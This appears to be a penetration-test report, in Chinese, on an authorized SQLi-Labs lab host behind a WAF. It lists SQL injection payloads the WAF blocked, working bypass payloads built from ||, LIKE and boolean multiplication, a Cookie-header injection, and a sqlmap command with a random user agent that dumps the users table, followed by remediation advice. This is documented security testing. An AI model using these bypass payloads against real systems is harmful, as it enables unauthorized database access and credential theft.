# 授权靶机渗透报告

## 1. 目标与授权

- 目标：`http://192.168.140.172/sql/sql/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 时间窗：2026-12-10 07:22 - 07:33 (UTC-5)
- 测试环境：本地靶场（SQLi-Labs），前置 Pingora AI WAF
- 结论：**SQL 注入成立，WAF 可被绕过并完整脱库**（无需 user/root flag，目标是 Web 层证明）

## 2. 攻击链

```text
HTTP 指纹 → 单引号确认注入 → 发现 WAF 只拦 and/or/union/函数/注释
→ 用 || 与字符串/ LIKE 布尔表达式绕过 → 手工脱 users 表
→ 发现 Cookie/UA/Referer 未被检查、sqlmap UA 被黑名单
→ 换随机 UA + Cookie 注入，sqlmap 自动 UNION 脱库
```

## 3. 信息收集

| 端口 | 服务 | 版本 | 备注 |
| --- | --- | --- | --- |
| 80/tcp | http | Apache 2.4.23 (Win32) PHP 5.4.45 | Pingora WAF 前置 |

- 首页 `/sql/sql/` 为 SQLi-Labs 索引，Less-1..Less-22。
- 数据库：MySQL >= 5.1，schema `security`，表 `users`。
- WAF 拦截页：`Server: Pingora`，`403 Request blocked by WAF.`

## 4. 漏洞验证

### 4.1 注入点存在

```http
GET /sql/sql/Less-1/?id=1'
```

```text
You have an error in your SQL syntax; ... near ''1'' LIMIT 0,1
```

单引号即可触发 MySQL 报错，说明后端拼接 SQL，且 WAF 未拦截/未屏蔽错误。

### 4.2 WAF 拦截范围（403）

```text
?id=1 and 1=1
?id=1' or 1=1--+
?id=-1 union select 1,2,3
?id=1' and sleep(3)--+
?id=1' and ascii(substr(@@version,1,1))>52--+
?id=1' --  /  #  /  /*
```

均返回 403（Pingora）。

### 4.3 WAF 绕过（200）

`Less-1` 的 `id` 参数：

```http
GET /sql/sql/Less-1/?id=999'||'a'='a        -> 200 返回 Dumb（真）
GET /sql/sql/Less-1/?id=999'||'a'='b        -> 200 无数据（假）
```

利用行过滤直接读取数据（不使用 SELECT/UNION/AND/函数/注释）：

```http
GET /sql/sql/Less-1/?id=999'||(id=2)||'
```

```text
Your Login name:Angelina<br>Your Password:I-kill-you
```

布尔乘法代替 AND、LIKE/REGEXP 代替 substr/ascii 同样可用：

```http
?id=999'||((id=1)*(password like 'D%'))||'   -> 命中 id=1
?id=999'||username like 'A%'||'              -> Angelina
```

## 5. 数据外泄结果

手工脚本 `artifacts/dump_rows.py` 遍历 `(id=N)`，13 行全部泄露：

| id | username | password |
| --- | --- | --- |
| 1 | Dumb | Dumb |
| 2 | Angelina | I-kill-you |
| 3 | Dummy | p@ssword |
| 4 | secure | crappy |
| 5 | stupid | stupidity |
| 6 | superman | genious |
| 7 | batman | mob!le |
| 8 | admin | admin |
| 9 | admin1 | admin1 |
| 10 | admin2 | admin2 |
| 11 | admin3 | admin3 |
| 12 | dhakkan | dumbo |
| 14 | admin4 | admin4 |

证据：`artifacts/users_dump.json`、`artifacts/raw_id1.html`、`artifacts/raw_id2.html`、
`artifacts/sqlmap/192.168.140.172/dump/security/users.csv`。

## 6. WAF 覆盖缺口

1. **Cookie 头完全不检查**
   ```http
   GET /sql/sql/Less-20/
   Cookie: uname=1' or 1=1-- -
   ```
   返回 200 并泄露 `Dumb:Dumb`；同样的字符串放在 URL 会被 403。
2. **User-Agent / Referer / X-Forwarded-For 内容不检查**：经典 payload 放头部均为 200。
3. **UA 黑名单过于简单**：UA 含 `sqlmap` 即 403（即使请求本身无害）；
   换成浏览器 UA 即 200。
4. **不识别 `||`、字符串比较、`LIKE`/`REGEXP`、布尔乘法**，可绕过后做布尔盲注/行过滤脱库。
5. **错误回显未关闭**，`?id=1'` 直接返回 MySQL 报错。

### sqlmap 自动化验证

```bash
sqlmap -u "http://192.168.140.172/sql/sql/Less-20/" \
  --cookie="uname=1*" --random-agent --batch \
  --dbms=mysql --level=2 --risk=1 --technique=BEU \
  --dump -D security -T users
```

结果：识别 `Generic UNION query (NULL) - 4 columns`，成功导出 13 条记录，
全程仅 1 次 403。说明用未被检查的 Cookie 头 + 随机 UA 可让标准 UNION
payload 通过 WAF。

## 7. 修复建议

- **统一解码后检测所有输入源**：query、body、Cookie、UA、Referer、XFF 等。
- **不要只靠关键字/正则**：对 `||`、`&&`、`LIKE`、`REGEXP`、布尔运算、
  括号组合、编码变形做语义归一化后再判定。
- **参数化查询**：根因修复，WAF 只做纵深防御。
- **关闭详细 SQL 报错**，统一错误页。
- **不要用 UA 黑名单**（`sqlmap` 等）作为安全控制；可被 `--random-agent` 秒绕。
- **对重复参数**（HPP）取一致值或直接拒绝。
- 建议对 `id` 参数做数字类型强校验（正例白名单）。
- 关联凭据（`admin/admin` 等）视为已泄露，需更换。

## 8. 失败与放弃的路径

| 路径 | 结果 | 放弃原因 |
| --- | --- | --- |
| `and/or/union/select/sleep/函数/注释` | 403 | WAF 关键字规则有效 |
| Less-11 POST 登录绕过 | 未成功 | 密码条件仍参与 AND；非目标必需 |
| sqlmap 默认 UA | 1819x 403 | UA 被黑名单，改随机 UA 后成功 |

## 9. 清理

- 未上传 webshell、未建立反弹 shell。
- 未修改目标任何配置/数据（仅 SELECT 读取）。
- 本地仅保留证据文件于 `engagements/http___192.168.140.172_sql_sql_/`。
- 无残留监听/隧道/后台进程。

## 10. 证据索引

| 文件 | 内容 |
| --- | --- |
| `artifacts/evidence_http.txt` | 403 拦截 vs 200 绕过、Cookie 注入、UA 黑名单原始响应 |
| `artifacts/users_dump.json` | 手工布尔过滤脱库结果 |
| `artifacts/raw_id1.html` / `raw_id2.html` | 原始响应（含 URL） |
| `artifacts/sqlmap/.../users.csv` | sqlmap 自动脱库 |
| `state/findings.md` / `state/attempts.md` | 结论与尝试记录 |